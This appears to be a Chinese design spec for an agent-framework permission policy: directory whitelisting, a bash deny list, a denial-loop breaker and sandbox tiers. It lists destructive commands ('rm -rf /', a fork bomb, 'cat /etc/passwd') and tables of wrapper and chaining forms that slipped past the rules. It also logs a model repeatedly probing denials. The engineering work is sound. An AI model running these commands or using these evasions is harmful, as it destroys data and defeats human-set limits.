# 权限策略 plugin（cwd 白名单 + bash 禁命令）

> 状态：**accepted（已实现，typecheck 0 错 + policy 单测 10 + 集成 1 用例全绿）**。让决策点机制（before/tool）承载真实权限：工具能跑 bash/改文件后，需要沙箱/权限边界（tools.md Out of Scope：沙箱经 before/tool 决策点后续接）。
> 拒绝语义：**拒绝 → error result 回 LLM**（会话不中断，LLM 看错改法/放弃）——非 throw 中止。

## Problem Statement

工具已能真实执行（bash/read/write 无沙箱，spec/tools.md 明示 v1 真实执行凭 env key 授权）。多轮对话可反复调工具——真实风险点：agent 可能 `rm -rf`、读写任意路径。决策点 before/tool 已存在但零拦截。需要最小可用权限策略验证决策点能承载安全边界。

## Solution

一个挂在 before/tool 决策点的 policy 函数：**cwd 白名单**（read/write/bash 只在指定工作目录内，路径逃逸拒绝）+ **bash 禁命令**（危险命令如 `rm -rf` 拒绝）。拒绝不 throw——tool-dispatch 识别拒绝后 append tool/result error「权限拒绝：…」，LLM 看错改法。

### 领域语言

**policy（权限策略）**：决定某工具调用是否允许的函数，挂在 before/tool 决策点。
_Avoid_: 把策略硬编码进工具 run（工具是无权限概念的可替换实现，权限是外层策略）。

## User Stories

1. 作为用户，我想 agent 只读写我指定的工作目录，以便它不乱碰系统文件。
2. 作为用户，我想 agent 不能执行危险命令（rm -rf /、格式化等），以便降低破坏风险。
3. 作为 agent，我想被拒时收到 error result 而非中断，以便换个允许的路径/命令继续。
4. 作为核心，我想权限策略经 before/tool 决策点挂载，以便不入侵工具实现、可插拔可替换。

## Implementation Decisions

### 1. 拒绝表达（Q1：error result 回 LLM 不 throw）

`before/tool` listener 签名 `(call, next) => PendingToolCall`，无法直接表达"拒绝但继续"（只能 return 改后 call 或 throw）。**约定**：policy 拒绝时 return `{ ...call, input: { __policyDenied: '<原因>' } }`——tool-dispatch 识别 `__policyDenied` 标记 → append tool/result error「权限拒绝：<原因>」→ 回 request。LLM 看错改法。

- 哨兵键 `__policyDenied` 是策略与 dispatch 层契约——**记 spec 防 magic**（避免 _parseError 教训重演）。
- tool-dispatch 改造：执行前检查 input 是否含 `__policyDenied`，含则直接 error result，不调工具。

### 2. policy 函数（挂在 before/tool）

```ts
createPolicy({ cwd, forbiddenCommands }): (call) => PendingToolCall
// 返回一个 before/tool listener，用户 ctx.on('before/tool', policy)
```

- **cwd 白名单**：read_file / write_file / bash 的路径/命令作用域必须在 `cwd` 内。路径逃逸（`../`、绝对路径出 cwd）→ 拒绝。
  - read_file/write_file：解析 path 的绝对路径，须在 `cwd` 内（resolve 判定，防 `../` 逃逸）。**放行时把相对 path 重写为 cwd 内绝对路径**——工具执行不再按进程 cwd 解析，与白名单判定一致（自审补：原放行原样相对串，config.cwd≠进程 cwd 时偏离）。
  - **路径包含判定的口径（`G2-42`）**：用 `path.relative` 而不是字符串前缀 —— `'/a/bc'.startsWith('/a/b')`
    那个经典坑会让**兄弟目录**被当成子目录放行；本仓的 `withinByString()` 就是 `relative` 判定
    （`rel === '' || (rel !== '..' && !rel.startsWith('..'+sep) && !isAbsolute(rel))`）。
  - **两级判定**：字符串判不过时再取**真身**（`canonicalize`：对已存在的部分 `realpath`、不存在的尾段接回）
    重判一次 —— 于是**软链指向界外**会被抓住，而「逻辑路径与物理路径指同一处」不再被误拒
    （判据：`bash-escape.test.ts` 的「经符号链接」与「真的在外面」两组）。这比「声明不解析 symlink」更强，
    所以本仓**不**做后者那句声明，改声明它自己的残余（下一条）。
  - **残余（如实记）**：①**TOCTOU** —— 检查与使用之间把路径换成指向界外的软链，静态判定看不见
    （真边界是 OS 沙箱与文件系统权限）；②**不存在的尾段取不到真身**，那一级只能按字符串结论走
    （写新文件时正是这种形状）。两条都不假装完备。
  - bash：无法静态知道命令读写哪，策略上 bash 命令必须**在 cwd 下执行**——bash 工具加 `cwd` 执行选项（execFile cwd），policy 校验 command 的目录目标是否跑到 cwd 外（2026-09-13 起为解析型判定，见下「逃逸判定重写」；此前是 `cd /` 子串），主要靠禁命令表兜底危险操作。
- **bash 禁命令**：command 匹配 `forbiddenCommands`（默认 `rm -rf /`、`mkfs`、`dd if=`、`shutdown`、`:(){:|:&};:` fork 炸弹等）→ 拒绝。子串/正则匹配。

### 3. 挂载形态

policy 是普通函数，用户/核心装配时：
```ts
decision.on('before/tool', createPolicy({ cwd, forbiddenCommands }))
```
演示：AgentRunner 或 CLI 装配时可传 policy（CLI 用 cwd 当白名单 + 默认禁命令）。可选——policy 作为可挂 listener，装配在调用方。

### 4. 目录

`packages/core/src/agent/policy.ts`（policy 函数 + 拒绝标记导出）+ 测试。core 内（与 tools 同仓同版，不独立发版——沿用 tools 发版决策）。

## Testing Decisions

- **测什么**：policy 的允许/拒绝判定 + tool-dispatch 的拒绝→error result 路径。
- **好测试的样子**：①read_file 路径在 cwd 内 → 允许；②read_file `../` 逃逸 cwd → 拒绝标记；③bash `echo hi` → 允许；④bash `rm -rf /` → 拒绝标记；⑤tool-dispatch 遇 `__policyDenied` → append tool/result error「权限拒绝」不调工具；⑥拒绝后 LLM 看错改允许路径 → 成功（tool 循环集成）。
- **在哪测**：`packages/core/test/agent/policy.test.ts`（纯函数）+ 集成到 tool 循环测试。
- **seam 确认**：policy 纯函数（输入 call → 输出 call/拒绝标记）；tool-dispatch 的拒绝分支。

## Out of Scope

- 完整沙箱（子进程隔离/权限降级——后续）。
- 细粒度 ACL / 按会话授权确认。
- 多策略组合框架。

## 拒绝熔断（denial-loop，2026-09-13）

**动机**：今天没有任何东西管「被策略拒了多少次」。相邻的两样都**不管拒绝**——
`repeat-reminder` 判的是「同工具 + 规范化同参数」的**重复**（阈值 [3,5,8]），
`completion-guard` 管的是「没声明完成 / 没验证」。于是模型可以**换着参数一路撞同一类拒绝**
（用例里就是 `rm -rf /tmp/a` → `/b` → `/c`），直到预算耗尽。

**参照**：claudecode `denialTracking.ts:12-14` 的 `maxConsecutive:3` / `maxTotal:20`。

**实现**（`agent/denial.ts` + 接进 `completion-guard`）：

- **前缀单一来源**：dispatch 渲染 deny 用 `POLICY_DENY_PREFIX`（`tool-dispatch.ts`），计数识别用它读——
  两处各写字面量改一处就静默失联，故有一条**行为级耦合用例**（真跑 executeCall + 真 deny 策略）钉住。
- **尾部连续语义**：连续计数取窗口**尾部**——中途成功过一次就不算「还在撞墙」（否则早先的拒绝会永久毒化判定）；
  累计计数独立保留（每次都被别的结果打断也能在 20 次时止损）。
- **拦截点：循环中**（`session/scheduler/steps/denial-guard.ts`，2026-09-13 真跑后从「结束门」挪进来）。
  **真跑证据**（Run 5）：模型最长**连续被拒 10 次**、累计 17 次，却一次提醒都没发——因为原先只在
  结束门检查、且连续是**尾部**语义，而它中途用只读命令做对照、末尾又调了成功的
  `declare_unverifiable`，到门口连续已归零；累计 17 < 20 也没到止损线。
  也就是说：**只要模型最后收得住，熔断就永远沉默**，而它要拦的正是「正在打转」那一刻。
  挪进循环后 `tool-dispatch → denial-guard → budget-guard`，每批工具结果查一次。
- **阈值改为「连续跨档提醒 + 累计直接中止」**：连续跨 `[3,5,8]` 各提醒一次
  （同一段连续里不重复；连续归零后重新计——新的一段打转值得再提醒）；
  **累计 ≥20 → 直接中止**（不等模型收尾，模型从不停手也能被停下来）。
  **累计先判**（与当前连续无关）：真跑里模型的典型形态是「撞一次 → 换个只读命令做对照 → 再撞」，
  连续永远到不了 3，只有累计看得出它一直在撞。
- **分工**：提醒归**循环中的** `denial-guard`（它看得见「正在打转」）；完成门（`completion-guard`）
  遇拒绝回环**不再重复提醒**，直接如实止损——否则一次打转会发出三条纠正（循环一条 + 门口两条）。
- **止损语义**：`reason: 'denial-loop-abandoned'` → `stopReason: 'denial-loop'`
  （runner 里拒绝回环**优先于**「完成未确认」：它更具体——模型不是没声明完成，是在反复撞策略）。
- **不做「窗口峰值连续」**（原建议）：那是为「只在门口看」打的补丁；检查挪进循环后
  **live 连续**就是准确信号，峰值反而会把「早先撞过 3 次、之后恢复正常」的会话误报。
- **阈值可配**（`denialLimits: {maxConsecutive, maxTotal}`），缺省与参照一致。
- **与 `repeat-guard` 的分工（2026-09-14 补，含 class 档加入后的复核）**：被拒的调用同样进重复链
  （观测在结果之前，不看成败）。故「**同参数**反复撞同一个拒绝」由 `repeat-guard` 的 exact 档在 **12** 次止停；
  「**同程序、变参数**」（`rm -rf /tmp/a → /b → /c`）由它的 **class 档在 16** 次止停——**都早于累计 20**，
  这是有意的（更早停、且 reason 更具体）。于是 `denial-loop` 的累计 20 变成**兜底**：
  只有当被拒调用**连程序都在换**（`rm` → `dd` → `shred`）、或被成功调用/不同工具打断链时才轮到它。
  两条闸阈值重叠时**先到者停**，reason 告诉你哪条先到；**不为此调整任何阈值**（把 class 档抬到 20 以上
  会让它在「非拒绝的同程序打转」上过松，得不偿失）。
  E2E 按此划界：`denial-loop-e2e.test.ts` 的「从不停手」用例用**变程序** LLM（`DENIED_PROGRAMS` 轮换 +
  `forbiddenCommands` 配多项），同程序变参形态归 `repeat-guard.test.ts` 的 class 档用例
  （spec/repeat-reminder.md 决策 9）。

**Testing 判据**：`agent/denial.test.ts`（11 例：结构判据不靠文案猜、尾部连续、阈值、行为级耦合三条拒绝路径）；
`session/scheduler/denial-guard.test.ts`（7 例：未到档位零打扰 / 连续跨档提醒 / 同档不重复 / 归零重计 / 累计中止 / 两个阈值可配）；
`session/scheduler/completion-guard.test.ts`（+5 例：提醒文案带次数与原因、用尽即止损、中途成功不判回环、阈值可收紧）；
`agent/denial-loop-e2e.test.ts`（2 例：真 AgentRunner + 真 policy deny → `stopReason: 'denial-loop'`
且两次提醒落日志；不撞拒绝的普通会话零额外往返、无 stopReason）。
**变异验证**：①计数恒 0 → **9 条红**；②渲染前缀改字 → **2 条红**（耦合用例 + E2E）；
③去掉循环中的累计中止 → **3 条红**（含 E2E「模型从不停手也被中止」）；④去掉循环提醒 → **5 条红**。

## Further Notes

- **决策点价值验证**：本 spec 是 before/tool 决策点第一个真实消费者——证明「可插拔拦截」能承载安全，工具实现零入侵。
- `__policyDenied` 哨兵与 _parseError 教训不同：这次是 spec 明示的 dispatch 契约（非临时魔法键），且 tool-dispatch 识别它走 error result 不污染工具。
- 权限拒绝是**外层策略**，工具 run 无权限概念——换策略（拒绝/允许）不碰工具代码。

## 演进（Profile 三档 + bash 规则 DSL，commit 见 TODO）

- **Profile 三档自动放行 gate**（对齐 sirius sandbox-policy）：`PolicyConfig.profile`：danger-full（缺省）= 规则放行即自动；
  workspace = 副作用命令需 OS 沙箱激活（darwin sandbox-exec）否则降 ask；read-only = read_file 自动、write/edit 与副作用 bash 降 ask。
  文件写（write/edit/multiedit）在 workspace/read-only 下**恒降 ask**（daluo 沙箱只包 bash，文件写从不进沙箱，无 OS 保护）——
  只读工具（read_file/lsp）任何档自动放行。
  `SAFE_READONLY_PROGRAMS`（cat/ls/pwd/echo/head/tail/wc/grep/rg）任何档只读安全命令自动放行。
- **bash 规则 DSL**（对齐 sirius bash_rules，agent/bash-rules.ts）：{program, args?, action} token 前缀匹配 first-match；
  分词保守（含 `|&;<>()*?` 等元字符/未闭合引号 → 不分词不命中，绝不让歧义命令自动放行）。DSL deny 覆盖默认放行、allow 先于 ask 子串。
- **DEFAULT_FORBIDDEN 拆分（回炉4 修复「子串脆弱」）**：原 `rm -rf /`、`rm -fr /`、`chmod -R 777 /` 字面量防不住参数重排
  （`rm -rf --no-preserve-root /`）。改写为 **`DEFAULT_FORBIDDEN_RULES` program 规则**（`{program:'rm', args:[['-rf','-fr']]}`、
  `{program:'chmod', args:[['-R','-r','--recursive']]}`）——token 前缀匹配命中任何「递归强制删除/递归改权限」，不管目标与后续参数；
  `DEFAULT_FORBIDDEN` 仅保留无重排空间/含元字符的字符串兜底（`mkfs`/`dd if=`/`shutdown`/`reboot`/fork 炸弹）。
  **`DEFAULT_FORBIDDEN_RULES` 在 `createPolicy` 内部恒生效**（deny 优先于自定义 `bashRules`，后者追加在默认规则后）——
  调用方不传 `bashRules` 也默认受程序规则保护，消除子串绕过。
- cd/绝对路径逃逸仍为 deny 兜底（deny 优先于 DSL）。
- **逃逸判定重写（2026-09-13，证据驱动）**：旧实现是**子串**——`command.includes('cd /') || /^(?:sudo\s+)?\//`。
  它两个方向都错：①**误拒** cwd 内的合法绝对路径（真实会话日志里 `cd /d/DesktopProjects/Nodejs && ls`
  被拒 **6 次**，模型只好改成相对写法绕过）；②**漏判**它名字里写的逃逸——`cd ..`、`cd ~`、
  `cat /etc/passwd`、`ls ../../../` 在默认 danger-full 档下全是 ALLOW（`cd /` 子串只命中「cd + 斜杠」一种写法）。
  即：**成本（摩擦）真实存在，宣称的保护基本不存在**。故改为解析型判定（`agent/bash-escape.ts`）：
  - 按控制符（`&&`/`||`/`;`/`|`/换行）切段（引号内不切），段内分词取 `cd`/`pushd` 的**目标**与程序；
  - 目标是绝对路径 / 含 `..` / 家目录 → `resolve` 后与 cwd 比对：**在内 → 放行**（含 `a/../b` 这种没跑出去的），
    **在外 → deny**（拒因带出解析后的目标与 cwd，让负反馈可行动）；
  - `cd` 无参数（= 家目录）/ `~` → deny；程序本身是 cwd 外绝对路径 → deny；
  - 静态判不了（`$VAR`、`$(...)`、反引号、`cd -`）→ **ask**（非静默放行）；判不了就说不判不了。
  - 顺带修掉一处误判：引号里的文本不再算调用（`grep -n "cd /tmp" file` 此前会被误拒）。
  - **Git Bash 盘符形态归一（Windows 特有，同类摩擦的另一半）**：CLI 默认 shell 是 `bash.exe`，
    命令里的 `/d/DesktopProjects/Nodejs` 在**执行时**就是 `D:\DesktopProjects\Nodejs`；而 policy 用
    Node 的 win32 语义解析它 → `<当前盘>:\d\DesktopProjects\Nodejs` → 仍判成 cwd 外。故 win32 上先做
    `normalizeBashPath`（只翻译 `/<单字母>/...`），非 win32 不翻译（POSIX 下 `/d/x` 是真实绝对路径，
    平台守卫由用例锁住）；`/tmp`、`/usr/...` 这类 MSYS 特殊路径**不翻译**（确实在项目外）。
  - **真实数据重放（改前/改后对照，130 条真实 bash 命令）**：`deny→allow` **4**（cwd 的 MSYS 写法，
    即反复摩擦的来源）、`allow→allow` **124**、`deny→deny` **2**（`cd /tmp`、`cd /tmp/daluo-probe`，
    确实在项目外，保持拒）；**`allow→deny` 0 条**——修掉了误拒，且**没有引入新摩擦**（真逃逸的洞是
    补上的能力，不在旧日志里，由单测覆盖）。
  - **这不是安全边界，也不冒充**（与 plan 模式护栏同一调子）：字符串静态分析**不可能**穷尽 shell 语义，
    残余如实记档并有对应用例锁住认知——`bash -c "cd /tmp"`、`echo x > /tmp/f`（重定向写到外）、
    `cat /etc/passwd`（绝对路径**参数**读外）都判不出来。真边界是 OS 沙箱（darwin seatbelt / linux bwrap）
    与 profile gate；**Windows 没有 OS 沙箱**（A1 的修法另立，不靠字符串假装）。
  - 证据与用例：`bash-escape.test.ts`（42 例，含「MSYS 盘符形态」与「已知残余」两组：谁以为逃逸已完备，
    改期望值就会红）、`policy.test.ts` 4 例（cwd 内绝对路径放行 / `cd ..`·`cd ~` 拒 / 变量目标 ask /
    拒因含目标与 cwd）；**变异验证**：让判定恒返回 ok → 26 条转红。
- 路径工具并入 EDIT（read/write/edit 统一路径门 + read-only 降 ask）。

## 演进：`external` 工具的档位 gate（2026-09-16）

**缺口（先探针查实，再动手）**：档位约束此前只挂在两条支上——`bash`（`bashAutoApprove`）与
`pathScoped` 工具（`pathToolAutoApprove`）；其余工具走到函数末尾的「非路径工具放行」，
**不管 profile 是 read-only 还是 danger-full**。探针原样输出（`readOnly:false`、非路径、非 shell）：

| profile | 结论 |
|---|---|
| read-only | `allow` |
| workspace | `allow` |
| danger-full | `allow` |
| 对照 `write_file`（pathScoped）在 read-only | `ask` |

即 `read-only` 档名不副实：`web_fetch`（以及后来的插件网络工具）可以自由出网。
`web_fetch` 的注释称「2026-09-13 修」——实为只覆盖了 plan 模式与 MCP 只读暴露面。

**修法（不拿 `readOnly:false` 当代理判据）**：新增显式声明 `Tool.external`（`spec/tool-registry.md` 演进），
在 policy 的两处生效：

1. **普通分支**（放在 `readOnly` 自动放行**之前**）：`external === true && profile !== 'danger-full'` → **ask**。
   放在前面是刻意的——**自称只读也要问**：「不改状态」不等于「不暴露数据」（抓一个 URL 就能把数据编码进去带出来）。
2. **plan 分支**：`external === true` → **deny**（即使自称只读）。plan 的性质是只读探索，外网访问不在其中。

**为什么不做成「所有非路径副作用工具都 ask」**：那会把 subagent / workflow / remember / verify / send / stop
一并拦下（实测清单：`readOnly:false` 且非路径非 shell 的共 9 个，只有 `web_fetch` 真出网）——
用户没要多拦，工具语义也支持不拦。判据里专门留了一条**「不误伤」**钉住这件事。

**行为收紧（如实点出）**：`web_fetch` 在 read-only / workspace 档下从 `allow` 变成 `ask`
（这两档都是**显式**设置的；缺省 `danger-full` 不受影响）。


## 决策 9：**会话内**权限档——用户可双向切、模型只能申请往高（2026-09-18）

来源：`spec/web-ui.md` 未对齐清单第 2 项（dsh 的 composer 有 Access mode 芯片）。原文把它记成
「②排低」，卡的是 `spec/web-desktop.md` 待拍板第 3 条：**是否允许降档**（我们的 escalation 只能升）。
实读同行三家（dsh 的 Access mode、claudecode 的 shift+tab、codex 的 approval mode）**都是用户可双向切**；
"只能升"约束的是**模型自发**的 escalate。⇒ 定为：**用户双向、模型只升**（本片落地的口径）。

**只有一个真相**：新增契约成员 `policy/profile { profile, by?: 'user' | 'agent' }`，**两个写者写同一个事件**：
- 用户（composer 上的芯片）⇒ `POST /session-profile`，**可双向**（收紧与放宽都是显式决定）；
- 模型（升级工具，用户批准后）⇒ 同一事件、`by: 'agent'`（**"只能升"这条约束留在工具那一侧**，
  fold 不做第二套判断——那会变成两处规则）。

- **effect 生效值** = `会话事件（fold last-wins） ?? 启动环境那一档（DALUO_PROFILE）`。会话没有那个事件
  就用启动档（`/settings` 的 `profile` 回显的就是它，页面文案改叫「启动缺省」）。
- **生效时机 = 下一次请求**（与"会话内模型"同款：在跑的那一轮不打断）。服务端在每次 `/chat` 开头
  **按这个请求的日志**刷新生效档（`effectiveProfile`，policy 的 `getProfile` 闭包用时才读）。
  **边界如实说**：并发跑两个不同档的会话时它是"最后开跑的那个"（web 面一次跑一条，CLI 各自进程）。
- **UI**：composer 左侧一枚芯片（当前档 + 三项菜单 + 当前档标记），说明里写明「用户可双向切；
  模型自己只能申请往高（需你批准）；切完下一次请求生效」。

判据：server 3 条（落事件可重放 + 双向/坏输入各自拒 + **真 A/B**）+ 页面 1 条 + fold/schema；
**变异 9/9 转红**。**那条 A/B 是这一片的核心**：同一个"调 bash 写文件"的假模型，**启动档给相反的值、
会话档走事件**——只读臂必须被拦（拒绝原文里就写着 `profile=read-only`）、全权臂必须放行。
第一版两臂都是"启动档就是那个值"⇒ **根本没走会话档那条路**（变异证明它证不出切档生效，已改）。

**两处踩过的坑（记档）**：① 假模型按**整段历史**判有没有工具结果 ⇒ 同一会话第二轮直接跳过工具调用
（那条 A/B 空转，靠打印事件才看出来）——改成"只看本轮最后一条 user 之后"；② 芯片菜单第一版用
`bottom` 定位，而它的定位祖先是**页面顶部那行** ⇒ 菜单被摆到视口上方（实测 y=-171）——改成
`position:fixed` + 纯函数 `menuOffsetUp`（视口坐标）。

**顺带一条结构门拦下的**：页面里我写了 `escalate`（工具名）当注释 ⇒ `tool-names.test.ts` 的
「无歧义工具名不得作字面量」当场红。**门是对的**（页面本就不该认工具名），改文案而不是放宽门。

## 演进：交互式 shell（终端工具）与 bash **共用一扇门**（2026-09-18）

> 起因：用户口径「模型可用的终端工具：挂哪个权限档，以及**必须与 bash 共用 policy/沙箱门**」。
> 三家实读见 `TODO.md`（codex 把 PTY 收进**同一个 `ToolOrchestrator`**；dsh 的 `terminal-bash` 明写
> *under the shared sandbox policy*，且受限档拿不到后端时 **spawn 前就失败**、会话生命周期内**钉住模式**；
> **Tianshu 的 `git.ts` 是反例**——第二个 spawn 面零沙箱）。

**门的形状（本仓的落地）**：

1. **档位判定复用同一个函数**：新工具声明 `Tool.interactiveShell`，policy 里那条分支调的是
   `bashAutoApprove(profile, config, undefined)`——**与 bash 支同一个函数**（抄一份必然漂移）。
   交互式会话**没有 `command` 字符串可判**（长事务 + 输入是流），所以禁命令/逃逸/DSL/只读白名单那几步
   在它身上本来就不适用；它只继承档位与沙箱这两件。
2. **plan 模式与 bash 支 ③ 同一条处置**：有 OS 后端 ⇒ 放行但把沙箱切**只读档**；没有 ⇒ 问用户（带裸跑告警）。
3. **沙箱走同一条 spawn 缝隙**：`sandboxLaunch` 新增 `inner`（缺省行为一字不改），终端把
   `(shell, rc 参数)` 作为 inner 包进去——`seatbelt: /usr/bin/sandbox-exec -f profile <shell> …`。
   结构门判据把 `sandboxLaunch` 的**调用点集合**钉成 `{bash.ts, terminal/session.ts}` 两个：
   新增一条就是新增一个执行面，必须同时接围栏（Tianshu `git.ts` 正是漏在这）。
4. **会话钉档**：policy 每次调用注入 `shellTier`，工具把它与**开档时**那一份比——**窄了就拒发**
   （dsh：*a terminal opened with wider access cannot survive a downgrade*）。变宽照常可用。
   要换档就 `close` 再 `open`。
5. **围栏如实报**：结果里写实际 enforcement（`seatbelt`/`bwrap`/`none`），并把两种「没有围栏」分开说
   ——①当前档位没要求（危险档 / 关掉了开关）②要求了但平台无后端（裸跑）。**不许混成一句。**
6. **归属是构造性的**：终端工具持**私有 registry**，只能看/操作自己开的会话——
   模型够不到用户在网页面板里开的那个终端（不靠检查，靠拿不到）。

**判据（8 条 + 4 变异）**：逐组合对账（3 profile × plan × 后端可用性 = 12 组合，终端与 bash 的
allow/ask/deny 与注入的沙箱必须一致，外加阳性对照「结果得有多种形态」）；`inner` 包装；
结构门（沙箱调用点集合）；真 PTY 的 open/send/read/list/close + 钉档；围栏落到进程上；归属栅栏；
**接线判据**（声明 → `toolMetaOf` → policy）。

**活体抓了两次，都是判据看不见的那一类**：

- **第一次（重）**：真跑里终端**没有围栏**——`toolMetaOf` 是**显式字段清单**，漏了 `interactiveShell`
  ⇒ policy 那条分支根本没进，判定落到「非路径工具放行」。而当时的对账判据是**手造 meta** 喂 policy 的
  ⇒ 全绿。修后同一条活体：`（OS 围栏：seatbelt）`。**手造形状看不见接线**（同
  `green-suite-may-not-cover-the-shape`）。
- **第二次（轻）**：`status=[object Object]`（`sessionStatus` 是对象不是字符串）——活体一眼看见；
  已修成 `status=running`，并把它记进这条判据的由来。

**活体（真 `daluo run`，非 mock）**：危险档 → 模型自己 open/send/close，返回
`（OS 围栏：seatbelt）` 与 `status=running`，命令输出 `终端门-OK`；只读档 → `terminal open` 被拒，
原话 `权限拒绝：无交互通道，已拒绝——fail-safe（终端会话需用户确认（profile=read-only 非自动放行）：…）`，
且模型**没有改用 bash 绕过去**。

**仍未做（②，触发条件）**：后台 send + `job` 集成（dsh 有 `run_in_background`；我们的 bash 已有后台档）、
终端工具的系统提示指引段（插件层贡献不了 capability 指引，见 `spec/mcp-client.md` 演进节同一缺口）。

## 演进：bash 命令的「段 + 去壳」分析（S-04，2026-09-24）

**缺口是实测出来的，不是推演**（探针脚本与逐字输出见 `.scratch/s-04-2026-09-24/`）。`rm -rf /` 本身是
**deny**（`DEFAULT_FORBIDDEN_RULES` 命中 `policy.ts:61-66`），但下面这些**同一语义的写法在缺省
danger-full 档下全是 `allow`**：

| 写法 | 实测 | 根因 |
|---|---|---|
| `sudo rm -rf /`、`sudo -u root rm -rf /`、`env FOO=1 rm -rf /`、`env -i rm -rf /`、`nohup rm -rf /`、`command rm -rf /`、`nice -n 5 rm -rf /`、`timeout 5 rm -rf /`、`stdbuf -o0 rm -rf /`、`FOO=1 rm -rf /` | `allow` | 判 program 取 **`tokens[0]`（未去壳）**（`policy.ts:322,338`）⇒ 规则 `{program:'rm'}` 不命中 |
| `ls && rm -rf /`、`ls; rm -rf /`、`true \|\| rm -rf /`、`echo hi \| rm -rf /`、`ls && sudo rm -rf /`、`(rm -rf /)`（子 shell 括号同样触发元字符拒分词） | `allow` | `tokenizeCommand` 遇元字符即 `ok:false`（`bash-rules.ts:38`）⇒ `matchBashRules` 返回 `undefined`（`:90`）⇒ 不按规则处置，**继续走到 profile gate** |
| `bash -c "rm -rf /"`、`sh -c "rm -rf /"`、`xargs rm -rf`、`find . -exec rm -rf {} +` | `allow` | 程序名是 shell／包装器，**内层命令不可见** |

**同时更正本节一处过期口径**（上文「演进（Profile 三档 + bash 规则 DSL）」里那句）：

> 分词保守（含 `|&;<>()*?` 等元字符/未闭合引号 → 不分词不命中，**绝不让歧义命令自动放行**）

后半句**与实现不符**：`ok:false` 只是「不按规则处置」，policy 会**继续往下**走到 profile gate——
缺省 `danger-full` 档下那就是 `allow`。即「不命中」从来不等于「拦下」，**歧义分词实际是放行**（低档才是 ask）。
本片把这条歧义**收窄**（按段分词，见下），并把残余如实列出；「歧义 ⇒ 不放行」若要做成硬性质，
得是另一条独立规则（本片不做，见 Out of Scope）。

**Solution：一条命令 → 若干「命令段」，每段取「去壳后的真程序」**

新增 `agent/bash-command-scan.ts`，导出 `扫描命令(command): 命令段[]`：

```ts
interface 命令段 {
  raw: string          // 段原文（trim 过）
  层: string[][]       // 包装链各层 argv（由外到内）；第一层 = 本段分词
  program?: string     // 最内层**真程序**（剥完包装）；取不到 = undefined
  提权: boolean        // 该段经了提权包装（sudo/doas）
  动态: boolean        // 含重定向/变量/通配/命令替换 ⇒ 不可自动放行
  内层: 命令段[]       // 「参数是命令」的子命令（bash -c / xargs / find -exec）——危险判定要递归进去
}
```

三个"参数语义"分类（参考 `ZCode/apps/zcode-cli/packages/core/src/tool/handlers/bash-command-permission-policy.ts:19-83`
的 `HIGH_RISK_ROOT_COMMANDS` / `WRAPPER_OPTIONS_WITH_VALUES`，**逐条对号、不整段照抄**）：

1. **包装程序**（`包装层`）：程序后跟「选项…若干，其中带值选项要吃一个 token」再接真命令。
   表：`sudo`/`doas`（**提权**）、`env`（含 `KEY=VAL` 与 `-i/-u/-C/-S`）、`command`、`nohup`、`nice`（`-n N`）、
   `time`、`timeout`（`N`）、`stdbuf`（`-o0/-e0/-i0`）、`ionice`、`exec`、`eval`。
   **包装链深度上限 2**（对齐参考的 `wrapperDepth > 2 → undefined`）——防 `sudo env sudo …` 无限剥。
   每剥一层**都产出一条层**（不只留最内层）：自定义规则 `{program:'sudo', action:'ask'}` 仍须能命中。
2. **提权包装是「半个」包装**：去壳后真程序**用于危险判定**（`sudo rm -rf /` 必须与 `rm -rf /` 同判 deny），
   但**不许**借此拿「只读安全命令」的自动放行（`sudo grep x f` 不能自动放行——它申请的是提权）。
   这个区分是刻意的：把「剥壳」当纯粹的命令归一，会让提权悄悄继承只读档的免打扰。
3. **参数是命令的程序**（`命令位`）：`bash`/`sh`/`zsh`/`dash`/`ksh`/`fish` 的 `-c <脚本>`、
   `pwsh`/`powershell` 的 `-Command|-c`、`cmd` 的 `/c|/k`、`xargs`（首个非选项）、
   `find` 的 `-exec|-execdir|-ok`（其后的 token）。它们的「参数」是**下一条命令** ⇒ 递归成 `内层`（同样有界）。
   **`xargs`/`sh -c`/`busybox` 在 `command-semantics.ts:143-147` 里被有意排除**（那说的是**退出码**语义不同，
   与这里「参数是命令」是两件事——两张表各自服务一个消费者，**不合并**，见该文件头注释）。

**两条判定方向相反，必须分开算**（这是本片最容易做错的地方）：

- **危险判定（deny 侧）→ 逐段、逐层、递归**：段内每一层各拿自己的 argv 去 `matchBashRules`
  （`bash-rules.ts:89`，first-match 语义不变），命中 `deny` 即拒；再递归进 `内层`。**越宽越好**，
  只要不误伤无害命令（`rm file.txt`、`git commit -m "…"`、`find . -name '*.log' -exec rm -f {} +` 必须照旧放行）。
- **自动放行（allow 侧）→ 只有"整条命令都干净"才放**：**每段**都满足
  ①无 `动态` ②无 `提权` ③`内层` 为空 ④`program ∈ SAFE_READONLY_PROGRAMS`。
  反过来做（「任一段安全就放」）会立刻出事：`cat x > /etc/f` 的段是 `cat`——在安全白名单里，
  而它**在写**。这就是参考里 `isAnalysisSafeForPrefix` 要求 `!hasRedirects && !hasDynamicWords` 的原因。

**复用而不是再造**：段切分与段内分词**直接用 `bash-escape.ts` 的 `splitSegments`/`tokenizeSegment`**
（它们本来就在那里，且 `tokenizeSegment` 不因元字符拒绝分词），本片只把这两个函数加 `export`（**零位移**——
行数不变，理由注释写在消费方 `bash-command-scan.ts` 头部，照 `isGenuinePass` 先例）。
于是「一条命令怎么切段」全仓仍只有一处实现（`bash-escape.ts`），逃逸门与规则门共用同一份。

**改动面（`policy.ts` 普通 bash 支）**：①规则命中的 program 取「段.层」；②最终 profile gate 的 program
取「段.program（无动态/无提权/无内层时才算数）」；③禁命令子串检查与逃逸门**逐字不动**（前者拦分词器看不见的
形状如 fork 炸弹，后者管目录）。

**边界（如实记，都有对应用例锁认知）**：

- **plan 分支的无后端回退（`policy.ts` ④，win32）有意不动**：它是**明写的严格兜底**（"回退现状严格判据"），
  放宽它等于悄悄放松一个被记档为缺口的路径。故同一份 `SAFE_READONLY_PROGRAMS` 在两个消费点**应用方式不同**
  ——这是刻意的差异，不是漂移。
- **包装链/内层递归深度上限 2**：`bash -c "bash -c 'bash -c …'"` 三层以上看不见（残余）。
- **动态词一律不自动放行**：`$(…)`、`$VAR`、通配、重定向、`<()`。宁多问一句，不静默放行。
- **`eval` 只剥一层**；`bash -c "$X"` 的内层是变量 ⇒ 算「动态」，不递归。
- **命令替换（`$(…)` / 反引号）2026-10-31 已摊开（上游复盘 Tianshu `1005338f`）**：`$(…)` 与反引号体
  递归成 `内层`，并带 `子shell: true` 标记 ⇒ **只许命中 deny**（`echo $(rm -rf /)` 必须拒），
  **不许命中 allow**（`echo $(cat /etc/hosts)` 不能因内层 `cat` 命中 allow 而整条放行——那是放宽权限）。
